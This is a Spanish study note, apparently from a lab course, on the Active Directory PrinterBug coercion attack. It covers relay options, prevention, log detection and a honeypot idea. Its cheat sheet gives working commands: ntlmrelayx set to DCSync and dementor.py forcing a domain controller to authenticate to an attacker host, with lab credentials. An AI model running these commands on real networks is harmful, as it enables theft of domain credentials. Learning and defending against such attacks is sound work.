---
tags:
  - activedirectory
  - printerbug
  - ntlmrelay
  - coercion
---
## Conceptos Clave (TL;DR)

- **Print Spooler** está habilitado por defecto. El **PrinterBug** (Lee Christensen, 2018) abusa de `RpcRemoteFindFirstPrinterChangeNotification(Ex)` para forzar a una máquina (ej. un DC) a autenticarse contra otra, enviando su TGT. Microsoft lo considera "by-design".
- Opciones de follow-up con la conexión forzada:
  1. **Relay a otro DC y DCSync** (si SMB Signing está deshabilitado).
  2. Forzar la conexión a un servidor con **Unconstrained Delegation** para cachear su TGT.
  3. Relay a **ADCS** para obtener un certificado del DC.
  4. Relay para configurar **Resource-Based Delegation**.

## Herramientas Clave

| Herramienta | Uso |
|---|---|
| impacket-ntlmrelayx | Relay de la conexión |
| Dementor | Dispara el PrinterBug |

## Cheat Sheet de Comandos

```bash
# 1. Relay hacia DC2 para DCSync (requiere SMB Signing OFF en los DCs)
impacket-ntlmrelayx -t dcsync://172.16.18.4 -smb2support

# 2. Disparar el PrinterBug: forzar a DC1 (172.16.18.3) a conectar a Kali (172.16.18.20)
python3 ./dementor.py 172.16.18.20 172.16.18.3 -u bob -d eagle.local -p Slavi123
```

## Prevención

- Deshabilitar Print Spooler en todo lo que no sea servidor de impresión (sobre todo DCs).
- Registry: `RegisterSpoolerRemoteRpcEndPoint` = 2 bloquea las peticiones remotas (1 habilita).
- Habilitar **SMB Signing**.

## Detección (logs)

- Las conexiones del PrinterBug son demasiado genéricas.
- Con ntlmrelayx haciendo DCSync **no** se genera el 4662; pero sí un logon exitoso en DC1 cuyo origen es la IP de Kali, no la de un DC. Correlacionar logons de servidores core con sus IPs conocidas (estáticas).

## Honeypot

- Bloquear la salida de los servidores a los puertos **139** y **445**: el bug se dispara pero la conexión inversa no llega al atacante, y las conexiones bloqueadas son señal de compromiso. Mantener esos puertos abiertos entre DCs (replicación).
